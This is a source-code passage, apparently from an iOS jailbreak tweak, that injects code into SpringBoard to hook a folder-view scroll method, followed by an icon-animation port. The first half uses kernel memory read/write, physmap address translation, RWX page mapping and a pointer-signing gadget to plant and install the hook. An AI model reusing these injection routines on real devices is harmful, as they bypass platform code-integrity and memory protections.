        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, image + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(s, setjmpFn,
            (uint64_t[]){page + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }
}

static void rc_cyl_spill_strings(rc_session *s, uint64_t setjmpFn, uint64_t page)
{
    uint8_t image[RC_CYL_IMAGE_LEN];
    size_t stroff[12];
    memset(image, 0, sizeof(image));
    rc_cyl_build_strings(image, stroff);
    // strings live in 0x50-byte chunks 6..8 (0x1e0..0x2cf)
    for (int c = 6; c <= 8; c++) {
        uint64_t data[10] = {0};
        memcpy(data, image + (size_t)c * RC_SPILL_BYTES, RC_SPILL_BYTES);
        rc_session_call_data(s, setjmpFn,
            (uint64_t[]){page + (uint64_t)c * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }
}

static BOOL rc_cyl_slice(rc_session *s, double *sliceStart)
{
    if (rc_mono_now() - *sliceStart > RC_SLICE_SEC) {
        if (!rc_pause_slice(s)) return NO;
        *sliceStart = rc_mono_now();
    }
    return YES;
}

// ---- physmap read/write helpers for SpringBoard VAs ------------------------
typedef struct {
    uint64_t pbase, pend, delta, pmap, task;
    int ok;
} rc_pmb_ctx;

static int rc_pmb_ctx_init(rc_pmb_ctx *c, uint64_t task)
{
    memset(c, 0, sizeof(*c));
    c->task = task;
    uint64_t slide = gSystemInfo.kernelConstant.slide;
    if (!slide) return -1;
    c->pbase = kread64(RC_PMB_PHYSMAP_BASE + slide);
    c->pend  = kread64(RC_PMB_PHYSMAP_END + slide);
    if ((c->pbase >> 48) != 0xffff || c->pbase >= c->pend) {
        NSLog(@"[rc] cyl: physmap globals bad pbase=%#llx pend=%#llx",
              c->pbase, c->pend);
        return -1;
    }
    uint64_t pmap = rc_pmb_pmap_of_task(task, NULL, NULL, NULL);
    if (!pmap) {
        NSLog(@"[rc] cyl: pmap of task=%#llx not found", task);
        return -1;
    }
    uint64_t q[2] = {0};
    if (kreadbuf(pmap, q, sizeof(q)) != 0) {
        NSLog(@"[rc] cyl: pmap read failed pmap=%#llx", pmap);
        return -1;
    }
    c->pmap = pmap;
    c->delta = q[0] - q[1];
    c->ok = 1;
    NSLog(@"[rc] cyl: pmap=%#llx tte=%#llx ttep=%#llx delta=%#llx "
          "pbase=%#llx pend=%#llx", pmap, q[0], q[1], c->delta, c->pbase,
          c->pend);
    return 0;
}

static uint64_t rc_pmb_xlate(rc_pmb_ctx *c, uint64_t va)
{
    if (!c->ok) return 0;
    uint64_t pa = 0, pte = 0;
    rc_pmb_walk("cyl", c->pmap, va & ~0x3fffULL, c->pbase, c->pend,
                c->delta, &pa, &pte);
    if (!pa) return 0;
    uint64_t phys = pa + c->delta + (va & 0x3fffULL);
    if (!rc_pmb_in_physmap(phys, c->pbase, c->pend)) return 0;
    return phys;
}

static int rc_cyl_pread(rc_pmb_ctx *c, uint64_t va, void *buf, size_t len)
{
    uint8_t *out = (uint8_t *)buf;
    while (len) {
        size_t chunk = 0x4000 - (size_t)(va & 0x3fffULL);
        if (chunk > len) chunk = len;
        uint64_t phys = rc_pmb_xlate(c, va);
        if (!phys) return -1;
        if (kreadbuf(phys, out, chunk) != 0) return -2;
        out += chunk; va += chunk; len -= chunk;
    }
    return 0;
}

static int rc_cyl_pwrite(rc_pmb_ctx *c, uint64_t va, const void *buf, size_t len)
{
    const uint8_t *in = (const uint8_t *)buf;
    while (len) {
        size_t chunk = 0x4000 - (size_t)(va & 0x3fffULL);
        if (chunk > len) chunk = len;
        uint64_t phys = rc_pmb_xlate(c, va);
        if (!phys) return -1;
        if (krw_kwritebuf(phys, in, chunk) != 0) return -2;
        in += chunk; va += chunk; len -= chunk;
    }
    return 0;
}

// ---- method cache reset -----------------------------------------------------
static uint64_t rc_cyl_class_rw(rc_pmb_ctx *c, uint64_t cls)
{
    uint64_t bits = 0;
    if (rc_cyl_pread(c, cls + 0x20, &bits, 8) != 0) return 0;
    uint64_t rw = bits & 0x00007ffffffffff8ULL;
    if (!rw) return 0;
    uint32_t flags = 0;
    if (rc_cyl_pread(c, rw, &flags, 4) != 0) return 0;
    if (!(flags & (1u << 31))) return 0;   // RW_REALIZED
    return rw;
}

static int rc_cyl_kill_one_cache(rc_pmb_ctx *c, uint64_t cls, uint64_t emptyCache)
{
    uint8_t old[16] = {0}, neu[16] = {0}, rb[16] = {0};
    if (rc_cyl_pread(c, cls + 0x10, old, 16) != 0) return -1;
    uint64_t q0 = 0, q1 = 0;
    memcpy(&q0, old, 8);
    memcpy(&q1, old + 8, 8);
    uint64_t n0 = emptyCache & 0x0000ffffffffffffULL; // raw _objc_empty_cache
    uint64_t n1 = q1 & 0xffff000000000000ULL;         // keep _flags only
    memcpy(neu, &n0, 8);
    memcpy(neu + 8, &n1, 8);
    int w = rc_cyl_pwrite(c, cls + 0x10, neu, 16);
    int r = rc_cyl_pread(c, cls + 0x10, rb, 16);
    BOOL match = (r == 0) && memcmp(rb, neu, 16) == 0;
    NSLog(@"[rc] cyl: cache cls=%#llx old=%#llx,%#llx preopt=%d "
          "new=%#llx,%#llx w=%d r=%d match=%d",
          cls, q0, q1, (int)(q0 & 1), n0, n1, w, r, match);
    return match ? 0 : -1;
}

static int rc_cyl_kill_caches(rc_pmb_ctx *c, uint64_t root, uint64_t emptyCache)
{
    int rootOk = (rc_cyl_kill_one_cache(c, root, emptyCache) == 0);
    int total = rootOk, fails = rootOk ? 0 : 1;
    uint64_t queue[128];
    int head = 0, tail = 0;
    queue[tail++] = root;
    while (head < tail) {
        uint64_t cls = queue[head++];
        uint64_t rw = rc_cyl_class_rw(c, cls);
        if (!rw) continue;
        uint64_t sub = 0;
        if (rc_cyl_pread(c, rw + 0x10, &sub, 8) != 0) continue;
        int guard = 0;
        while (sub && guard++ < 64) {
            if (sub < 0x100000000ULL || sub > 0x7FFFFFFFFFULL || (sub & 7))
                break;
            if (rc_cyl_kill_one_cache(c, sub, emptyCache) == 0) total++;
            else fails++;
            if (tail < 128) queue[tail++] = sub;
            uint64_t srw = rc_cyl_class_rw(c, sub);
            if (!srw) break;
            if (rc_cyl_pread(c, srw + 0x18, &sub, 8) != 0) break;
        }
    }
    NSLog(@"[rc] cyl: cache kill done total=%d fails=%d visited=%d rootOk=%d",
          total, fails, tail, rootOk);
    return rootOk ? 0 : -1;
}

// ---- hinted mmap inside +-2GB of anchor ------------------------------------
static uint64_t rc_cyl_map_near(rc_session *s, uint64_t mmapFn, uint64_t munmapFn,
                                uint64_t anchor, double *sliceStart)
{
    uint64_t base = anchor & ~0xffffffULL;
    static const int k64[13] = { 1, 2, 3, 4, 5, 6, 7, 8, 10, 12, 16, 20, 26 };
    for (int side = 0; side < 2; side++) {
        for (int i = 0; i < 13; i++) {
            int64_t off = (int64_t)k64[i] * 0x04000000LL;
            if (side) off = -off;
            int64_t cand64 = (int64_t)base + off;
            if (cand64 < 0x100000000LL) continue;
            uint64_t cand = (uint64_t)cand64;
            int64_t d = (int64_t)(cand - anchor);
            if (d < -0x7fff0000LL || d > 0x7fff0000LL) continue;
            uint64_t r = rc_session_call(s, mmapFn,
                (uint64_t[]){cand, 0x4000, 3, 0x1002, (uint64_t)-1, 0}, 6, 8000);
            BOOL good = rc_cyl_page_ok(r);
            int64_t rd = good ? (int64_t)(r - anchor) : 0;
            BOOL inwin = good && rd >= -0x7fff0000LL && rd <= 0x7fff0000LL;
            NSLog(@"[rc] cyl: mmap hint=%#llx -> %#llx inwin=%d", cand, r, inwin);
            if (inwin) return r;
            if (good && munmapFn) {
                rc_session_call(s, munmapFn, (uint64_t[]){r, 0x4000}, 2, 8000);
            }
            if (!rc_cyl_slice(s, sliceStart)) return 0;
        }
    }
    return 0;
}

// ---- payload planting / exec ------------------------------------------------
static void rc_cyl_plant(rc_session *s, uint64_t setjmpFn, uint64_t page,
                         const uint64_t *ctxq)
{
    uint8_t image[RC_CYL_IMAGE_LEN];
    size_t stroff[12];
    memset(image, 0, sizeof(image));
    memcpy(image, rc_cyl_code, RC_CYL_CODE_BYTES);
    rc_cyl_patch_literal(image, page + RC_CYL_CTX_OFF);
    rc_cyl_build_strings(image, stroff);
    rc_cyl_spill(s, setjmpFn, page, image, RC_CYL_IMAGE_LEN);
    uint8_t ctximg[0xA0];
    memcpy(ctximg, ctxq, sizeof(ctximg));
    for (int i = 0; i < 2; i++) {
        uint64_t data[10] = {0};
        memcpy(data, ctximg + i * RC_SPILL_BYTES, RC_SPILL_BYTES);
        rc_session_call_data(s, setjmpFn,
            (uint64_t[]){page + RC_CYL_CTX_OFF +
                         (uint64_t)i * RC_SPILL_STRIDE},
            1, data, 10, 8000);
    }
    // fallback gadget: paciza x0 (pacia x0, xzr); ret
    uint32_t gw[2] = { 0xDAC103E0U, 0xD65F03C0U };
    uint8_t gimg[RC_SPILL_BYTES];
    uint64_t gdata[10] = {0};
    memset(gimg, 0, sizeof(gimg));
    memcpy(gimg, gw, sizeof(gw));
    memcpy(gdata, gimg, sizeof(gimg));
    rc_session_call_data(s, setjmpFn,
        (uint64_t[]){page + RC_CYL_GADGET_OFF}, 1, gdata, 10, 8000);
}

static BOOL rc_cyl_make_exec(rc_session *s, uint64_t mprotectFn, uint64_t page)
{
    uint64_t ret = rc_session_call(s, mprotectFn,
        (uint64_t[]){page, 0x4000, 5}, 3, 8000);
    int32_t mr = (int32_t)(uint32_t)ret;
    NSLog(@"[rc] cyl: mprotect rx page=%#llx ret=%d", page, mr);
    if (mr == 0) return YES;
    ret = rc_session_call(s, mprotectFn,
        (uint64_t[]){page, 0x4000, 7}, 3, 8000);
    mr = (int32_t)(uint32_t)ret;
    NSLog(@"[rc] cyl: mprotect rwx page=%#llx ret=%d", page, mr);
    return mr == 0;
}

static int rc_run_cylinder(void (^progress)(NSInteger stage))
{
    int ok = 0;
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (proc) {
        NSLog(@"[rc] cyl: SpringBoard proc from cache=%#llx", proc);
    } else {
        proc = rc_proc_by_name("SpringBoard");
    }
    if (!proc) {
        NSLog(@"[rc] cyl: SpringBoard not found");
        return -1;
    }
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int n = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        n = rc_task_threads2(task, threads, 16);
        thread = n > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] cyl: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, n, tro);
        if (n >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        NSLog(@"[rc] cyl: cached SpringBoard proc is stale; walking allproc");
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) {
            NSLog(@"[rc] cyl: SpringBoard not found after cache drop");
            return -1;
        }
    }
    if (n < 1 || !tro) {
        NSLog(@"[rc] cyl: no usable SpringBoard thread");
        return -1;
    }

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t objcGetClassFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getClass");
    uint64_t selRegFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "sel_registerName");
    uint64_t classGetMethodFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "class_getInstanceMethod");
    uint64_t methodGetImpFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "method_getImplementation");
    uint64_t methodSetImpFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "method_setImplementation");
    uint64_t mmapFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "mmap");
    uint64_t munmapFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "munmap");
    uint64_t mprotectFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "mprotect");
    uint64_t icacheFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "sys_icache_invalidate");
    uint64_t emptyCacheAddr =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_objc_empty_cache");
    NSLog(@"[rc] cyl: msgSend=%#llx setjmp=%#llx getClass=%#llx selReg=%#llx "
          "getMethod=%#llx getImp=%#llx setImp=%#llx mmap=%#llx munmap=%#llx "
          "mprotect=%#llx icache=%#llx emptyCache=%#llx",
          g_rcMsgSend, setjmpFn, objcGetClassFn, selRegFn, classGetMethodFn,
          methodGetImpFn, methodSetImpFn, mmapFn, munmapFn, mprotectFn,
          icacheFn, emptyCacheAddr);
    if (!g_rcMsgSend || !setjmpFn || !objcGetClassFn || !selRegFn ||
        !classGetMethodFn || !methodGetImpFn || !methodSetImpFn || !mmapFn ||
        !mprotectFn || !icacheFn) {
        NSLog(@"[rc] cyl: missing symbol");
        return -1;
    }

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] cyl: session start failed");
        return -1;
    }
    if (progress) progress(1);
    double sliceStart = rc_mono_now();
    uint64_t temp = 0, near = 0, chosen = 0;
    uint64_t method = 0, origImp = 0, clsFolder = 0, clsPage = 0;
    uint64_t sels[12] = {0};
    size_t stroff[12] = {0};
    uint64_t ctxq[20] = {0};
    {
        uint8_t simg[RC_CYL_IMAGE_LEN];
        memset(simg, 0, sizeof(simg));
        rc_cyl_build_strings(simg, stroff);
    }

    // ---- 1: temporary RW page for the class/selector name strings ----
    temp = rc_session_call(&s, mmapFn,
        (uint64_t[]){0, 0x4000, 3, 0x1002, (uint64_t)-1, 0}, 6, 8000);
    NSLog(@"[rc] cyl: temp string page=%#llx", temp);
    if (!rc_cyl_page_ok(temp)) {
        NSLog(@"[rc] cyl: temp mmap failed");
        goto out;
    }
    rc_cyl_spill_strings(&s, setjmpFn, temp);
    NSLog(@"[rc] cyl: strings planted at %#llx", temp + RC_CYL_STR_OFF);
    if (!rc_cyl_slice(&s, &sliceStart)) goto out;

    // ---- 2: resolve classes and selectors inside SpringBoard ----
    clsFolder = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){temp + stroff[0]}, 1, 8000);
    clsPage = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){temp + stroff[1]}, 1, 8000);
    NSLog(@"[rc] cyl: class SBFolderView=%#llx SBIconListView=%#llx",
          clsFolder, clsPage);
    if (!clsFolder || !clsPage) {
        NSLog(@"[rc] cyl: class lookup failed");
        goto out;
    }
    for (int i = 2; i < 12; i++) {
        sels[i] = rc_session_call(&s, selRegFn,
            (uint64_t[]){temp + stroff[i]}, 1, 8000);
    }
    NSLog(@"[rc] cyl: sels scroll=%#llx offset=%#llx bounds=%#llx subviews=%#llx "
          "count=%#llx objAt=%#llx isKind=%#llx frame=%#llx layer=%#llx setT=%#llx",
          sels[2], sels[3], sels[4], sels[5], sels[6], sels[7], sels[8],
          sels[9], sels[10], sels[11]);
    if (!sels[2] || !sels[3] || !sels[4] || !sels[5] || !sels[6] || !sels[7] ||
        !sels[8] || !sels[9] || !sels[10] || !sels[11]) {
        NSLog(@"[rc] cyl: selector lookup failed");
        goto out;
    }
    if (!rc_cyl_slice(&s, &sliceStart)) goto out;

    // ---- 3: method + original IMP ----
    method = rc_session_call(&s, classGetMethodFn,
        (uint64_t[]){clsFolder, sels[2]}, 2, 8000);
    NSLog(@"[rc] cyl: method=%#llx", method);
    if (!method) {
        NSLog(@"[rc] cyl: class_getInstanceMethod returned NULL");
        goto out;
    }
    origImp = rc_session_call(&s, methodGetImpFn,
        (uint64_t[]){method}, 1, 8000);
    NSLog(@"[rc] cyl: origIMP=%#llx", origImp);
    if (!origImp) {
        NSLog(@"[rc] cyl: origIMP NULL");
        goto out;
    }

    // ---- 4: decode the small method + physmap diagnostics ----
    uint64_t mStripped = method & 0x7FFFFFFFFFULL;
    uint64_t mPtr = mStripped & ~3ULL;
    uint64_t impSlot = mPtr + 8;
    uint64_t origRaw = origImp & 0x7FFFFFFFFFULL;
    NSLog(@"[rc] cyl: kindTag=%#llx mPtr=%#llx impSlot=%#llx origRaw=%#llx",
          method & 3, mPtr, impSlot, origRaw);
    rc_pmb_ctx pmb;
    BOOL havePmb = (rc_pmb_ctx_init(&pmb, task) == 0);
    BOOL entryOk = NO;
    if (havePmb) {
        uint8_t ment[16] = {0};
        int r = rc_cyl_pread(&pmb, mPtr, ment, 16);
        int32_t nameOff = 0, typesOff = 0, impRel = 0;
        memcpy(&nameOff, ment, 4);
        memcpy(&typesOff, ment + 4, 4);
        memcpy(&impRel, ment + 8, 4);
        uint64_t tgt = impSlot + (int64_t)impRel;
        entryOk = (r == 0) && (tgt == origRaw);
        NSLog(@"[rc] cyl: method entry r=%d bytes=%02x%02x%02x%02x "
              "%02x%02x%02x%02x %02x%02x%02x%02x nameOff=%d typesOff=%d "
              "impRel=%d target=%#llx matchOrig=%d",
              r, ment[0], ment[1], ment[2], ment[3], ment[4], ment[5],
              ment[6], ment[7], ment[8], ment[9], ment[10], ment[11],
              nameOff, typesOff, impRel, tgt, tgt == origRaw);
        uint64_t q[8] = {0};
        int r1 = rc_cyl_pread(&pmb, 0x1846ef9c0ULL, q, 64);
        NSLog(@"[rc] cyl: libobjc@1846ef9c0 r=%d %016llx %016llx %016llx "
              "%016llx %016llx %016llx %016llx %016llx",
              r1, q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7]);
        memset(q, 0, sizeof(q));
        int r2 = rc_cyl_pread(&pmb, 0x1846efaa0ULL, q, 64);
        NSLog(@"[rc] cyl: libobjc@1846efaa0 r=%d %016llx %016llx %016llx "
              "%016llx %016llx %016llx %016llx %016llx",
              r2, q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7]);
        uint64_t cam = 0, cfu = 0, bits = 0;
        rc_cyl_pread(&pmb, clsFolder + 0x10, &cam, 8);
        rc_cyl_pread(&pmb, clsFolder + 0x18, &cfu, 8);
        rc_cyl_pread(&pmb, clsFolder + 0x20, &bits, 8);
        NSLog(@"[rc] cyl: class=%#llx cache=%#llx cacheUnion=%#llx preopt=%d "
              "bits=%#llx rw=%#llx",
              clsFolder, cam, cfu, (int)(cam & 1), bits,
              bits & 0x00007ffffffffff8ULL);
    }

    // ---- 5: context block ----
    ctxq[0] = g_rcMsgSend & 0x7FFFFFFFFFULL;
    ctxq[1] = origRaw;
    ctxq[2] = sels[3];   // contentOffset
    ctxq[3] = sels[4];   // bounds
    ctxq[4] = sels[5];   // subviews
    ctxq[5] = sels[6];   // count
    ctxq[6] = sels[7];   // objectAtIndex:
    ctxq[7] = sels[8];   // isMemberOfClass:
    ctxq[8] = sels[9];   // frame
    ctxq[9] = sels[10];  // layer
    ctxq[10] = sels[11]; // setTransform:
    ctxq[11] = clsPage;
    ctxq[12] = rc_cyl_dbl(0.9);
    ctxq[13] = rc_cyl_dbl(-1.0 / 900.0);
    ctxq[14] = rc_cyl_dbl(1.0);
    ctxq[15] = rc_cyl_dbl(-1.0);
    ctxq[16] = rc_cyl_dbl(-0.5);
    ctxq[17] = rc_cyl_dbl(1.0 / 24.0);
    ctxq[18] = rc_cyl_dbl(-1.0 / 6.0);
    ctxq[19] = rc_cyl_dbl(1.0 / 120.0);

    // ---- 6: hinted mmap inside +-2GB of the imp field ----
    if (havePmb) {
        near = rc_cyl_map_near(&s, mmapFn, munmapFn, impSlot, &sliceStart);
        NSLog(@"[rc] cyl: near page=%#llx (impSlot=%#llx)", near, impSlot);
    }
    chosen = near ? near : temp;

    // ---- 7: plant full payload at chosen, make executable, flush icache ----
    rc_cyl_plant(&s, setjmpFn, chosen, ctxq);
    NSLog(@"[rc] cyl: payload planted at %#llx (ctx=%#llx)",
          chosen, chosen + RC_CYL_CTX_OFF);
    if (!rc_cyl_slice(&s, &sliceStart)) goto out;
    if (!rc_cyl_make_exec(&s, mprotectFn, chosen)) {
        if (!near || chosen == temp) {
            NSLog(@"[rc] cyl: no executable page; aborting before hook");
            goto out;
        }
        NSLog(@"[rc] cyl: near page not executable; retry on temp");
        chosen = temp;
        rc_cyl_plant(&s, setjmpFn, chosen, ctxq);
        if (!rc_cyl_make_exec(&s, mprotectFn, chosen)) {
            NSLog(@"[rc] cyl: temp page not executable either; abort");
            goto out;
        }
    }
    rc_session_call(&s, icacheFn, (uint64_t[]){chosen, 0x500}, 2, 8000);
    NSLog(@"[rc] cyl: icache flushed chosen=%#llx", chosen);
    if (!rc_cyl_slice(&s, &sliceStart)) goto out;

    // ---- 8a: direct patch of the small method's relative imp offset ----
    if (havePmb && entryOk && near && chosen == near) {
        int64_t diff = (int64_t)(chosen - impSlot);
        BOOL fits = (diff >= -0x80000000LL) && (diff <= 0x7FFFFFFFLL);
        uint8_t old8b[8] = {0};
        int rr0 = rc_cyl_pread(&pmb, impSlot, old8b, 8);
        uint64_t old8 = 0;
        memcpy(&old8, old8b, 8);
        uint32_t rel = (uint32_t)(int32_t)diff;
        uint8_t new8b[8];
        memcpy(new8b, old8b, 8);
        memcpy(new8b, &rel, 4);
        uint64_t new8 = 0;
        memcpy(&new8, new8b, 8);
        NSLog(@"[rc] cyl: direct patch slot=%#llx old=%#llx diff=%lld fits=%d "
              "new=%#llx rr=%d", impSlot, old8, diff, fits, new8, rr0);
        if (fits && rr0 == 0) {
            int w = rc_cyl_pwrite(&pmb, impSlot, new8b, 8);
            uint8_t rb[8] = {0};
            int r = rc_cyl_pread(&pmb, impSlot, rb, 8);
            uint64_t rbq = 0;
            memcpy(&rbq, rb, 8);
            NSLog(@"[rc] cyl: slot write=%d readback=%#llx match=%d",
                  w, rbq, rbq == new8);
            if (rbq == new8) {
                uint64_t cur = rc_session_call(&s, methodGetImpFn,
                    (uint64_t[]){method}, 1, 8000);
                uint64_t curS = cur & 0x7FFFFFFFFFULL;
                NSLog(@"[rc] cyl: verify runtime IMP=%#llx stripped=%#llx "
                      "page=%#llx %s", cur, curS, chosen,
                      curS == chosen ? "INSTALLED" : "MISMATCH");
                if (curS == chosen) {
                    if (!emptyCacheAddr) {
                        NSLog(@"[rc] cyl: WARN _objc_empty_cache missing; "
                              "cache not reset");
                    } else {
                        int ck = rc_cyl_kill_caches(&pmb, clsFolder,
                                                    emptyCacheAddr);
                        NSLog(@"[rc] cyl: kill_caches ret=%d", ck);
                    }
                    ok = 1;
                    NSLog(@"[rc] cyl: HOOK INSTALLED (direct) clsFolder=%#llx "
                          "sel=%#llx page=%#llx", clsFolder, sels[2], chosen);
                }
            }
        }
    }

    // ---- 8b: fallback: paciza-sign the IMP, method_setImplementation ----
    if (!ok) {
        NSLog(@"[rc] cyl: direct path unavailable/failed; trying signed "
              "method_setImplementation");
        uint64_t gadget = chosen + RC_CYL_GADGET_OFF;
        uint64_t signedImp = rc_session_call(&s, gadget,
            (uint64_t[]){chosen}, 1, 8000);
        NSLog(@"[rc] cyl: paciza page=%#llx -> signed=%#llx", chosen, signedImp);
        uint64_t ret = rc_session_call(&s, methodSetImpFn,
            (uint64_t[]){method, signedImp}, 2, 8000);
        NSLog(@"[rc] cyl: method_setImplementation(signed) -> old=%#llx", ret);
        uint64_t cur = rc_session_call(&s, methodGetImpFn,
            (uint64_t[]){method}, 1, 8000);
        uint64_t curS = cur & 0x7FFFFFFFFFULL;
        NSLog(@"[rc] cyl: verify IMP=%#llx stripped=%#llx page=%#llx %s",
              cur, curS, chosen, curS == chosen ? "INSTALLED" : "MISMATCH");
        ok = (curS == chosen);
        if (ok) {
            NSLog(@"[rc] cyl: HOOK INSTALLED (runtime) clsFolder=%#llx "
                  "sel=%#llx page=%#llx", clsFolder, sels[2], chosen);
        }
    }

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] cyl done ok=%d", ok);
    return ok ? 0 : -1;
}

// ===========================================================================
// KunIconDance port (preview, one-shot) -- v5-dance-ext8
//
// Motion data + pose math ported from KunIconDance.dylib (wkk): 420 frames of
// 37 floats (18 skeleton points + visibility), 25 fps, 16.8 s loop.  The
// choreography recomputes figure poses in Terminus, bakes them into
// CAKeyframeAnimation keyframes (CATransform3D per sample), ships the archive
// to SpringBoard (loopback http / file / pasteboard fallback), and installs a
// one-shot stage: blur + icon snapshot sprites + animations, all starting at
// a common future CACurrentMediaTime T0 and self-removing after 18.0 s.
// ===========================================================================
#import <UIKit/UIKit.h>
#import <QuartzCore/QuartzCore.h>
#include <math.h>
#include <dlfcn.h>
#include <errno.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <unistd.h>
#include "cxk_motion.h"

typedef struct { double x, y, rot, scale, alpha, z; } cxk_pose_t;

#ifndef M_PI
#define M_PI 3.14159265358979323846
#endif

static void cxk_sample_frame_interp(double f, double pts[18][2], double *pv)
{
    double d = f;
    if (d < 0.0) d = 0.0;
    if (d > 419.0) d = 419.0;
    long i = (long)d;
    long i0 = (i < 418) ? i : 418;
    double fr = d - (double)i;
    long ib = i0 + 1;
    const float *a = &kCxkMotion[i * 37];
    const float *b = &kCxkMotion[ib * 37];
    // A always uses the truncated index (which may be 419 -> same as B)
    if (i > i0) a = &kCxkMotion[419 * 37];
    for (int k = 0; k < 18; k++) {
        pts[k][0] = (double)a[2 * k] + ((double)b[2 * k] - (double)a[2 * k]) * fr;
        pts[k][1] = (double)a[2 * k + 1] + ((double)b[2 * k + 1] - (double)a[2 * k + 1]) * fr;
    }
    *pv = (double)a[36] + ((double)b[36] - (double)a[36]) * fr;
}

static void cxk_sample_motion(double t, double pts[18][2], double *pv)
{
    double tt = fmod(t, 16.8);
    if (tt < 0.0) tt += 16.8;
    double f = tt / 0.04;
    cxk_sample_frame_interp(f, pts, pv);
    if (tt > 16.6) {
        double u = (tt - 16.6) / 0.2;
        double s;
        if (u <= 0.0) s = 0.0;
        else if (u >= 1.0) s = 1.0;
        else s = u * u * (3.0 - 2.0 * u);
        double p0[18][2];
        double v0 = 0.0;
        cxk_sample_frame_interp(0.0, p0, &v0);
        for (int k = 0; k < 17; k++) {
            pts[k][0] += (p0[k][0] - pts[k][0]) * s;
            pts[k][1] += (p0[k][1] - pts[k][1]) * s;
        }
        double vt = *pv;
        if (vt < 0.05) {
            pts[17][0] = p0[17][0];
            pts[17][1] = p0[17][1];
        } else if (v0 < 0.05) {
            // keep pts[17]
        } else {
            pts[17][0] += (p0[17][0] - pts[17][0]) * s;
            pts[17][1] += (p0[17][1] - pts[17][1]) * s;
        }
        *pv = vt + (v0 - vt) * s;
    }
}

static void cxk_emit_polyline(cxk_pose_t *tmp, long *pidx, long limit,
                              double scaleXY, double midX, double baseY,
                              double minX8, double maxXm8, double iconScale,
                              const double *flat, int npts, long count,
                              double zbase, double rot)
{
    if (count < 1) return;
    double total = (double)count;
    long segMax = (long)npts - 2;
    if (segMax < 0) segMax = 0;
    if (segMax > 7) segMax = 7;
    for (long j = 0; j < count; j++) {
        if (*pidx >= limit) break;
        double d0 = 0.0, d1 = 0.0;
        if (npts < 1) {
            d0 = 0.0; d1 = 0.0;
        } else if (npts == 1) {
            d0 = flat[0]; d1 = flat[1];
        } else {
            double px = flat[0], py = flat[1];
            double dists[8];
            double sum = 0.0;
            int nseg = npts - 1;
            if (nseg > 8) nseg = 8;
            for (int k = 0; k < nseg; k++) {
                double x2 = flat[(k + 1) * 2];
                double y2 = flat[(k + 1) * 2 + 1];
                double dx = x2 - px, dy = y2 - py;
                double len = hypot(dx, dy);
                dists[k] = len;
                sum += len;
                px = x2; py = y2;
            }
            double target = ((double)j + 0.5) / total;
            if (target > 1.0) target = 1.0;
            if (target < 0.0) target = 0.0;
            target *= sum;
            long seg = 0;
            long lastSeg = npts - 1;
            for (;;) {
                double len = dists[seg];
                if ((target > len) && (segMax != seg)) {
                    target -= len;
                    seg++;
                    if (seg == lastSeg) {
                        d0 = flat[lastSeg * 2];
                        d1 = flat[lastSeg * 2 + 1];
                        break;
                    }
                    continue;
                }
                double frac = (len > 1e-6) ? (target / len) : 0.0;
                double x1 = flat[seg * 2], y1 = flat[seg * 2 + 1];
                double x2 = flat[(seg + 1) * 2], y2 = flat[(seg + 1) * 2 + 1];
                d0 = x1 + (x2 - x1) * frac;
                d1 = y1 + (y2 - y1) * frac;
                break;
            }
        }
        double X = d0 * scaleXY + midX;
        if (X > maxXm8) X = maxXm8;
        if (X < minX8) X = minX8;
        double Y = baseY - d1 * scaleXY;
        long idx = *pidx;
        tmp[idx].x = X;
        tmp[idx].y = Y;
        tmp[idx].rot = rot;
        tmp[idx].scale = iconScale;
        tmp[idx].alpha = 1.0;
        tmp[idx].z = zbase + (double)j;
        *pidx = idx + 1;
    }
}

static void cxk_compute_poses(double t, double rx, double ry, double rw,
                              double rh, double baseIconSize, long ballIndex,
                              long count, cxk_pose_t *out)
{
    if (count < 1) return;
    const double MaxY = 1.1484949588775635;
    const double MaxRootX = 0.1433189958333969;
    const double MaxLocalX = 0.4782490134239197;
    double pts[18][2];
    double mv = 1.0;
    cxk_sample_motion(t, pts, &mv);
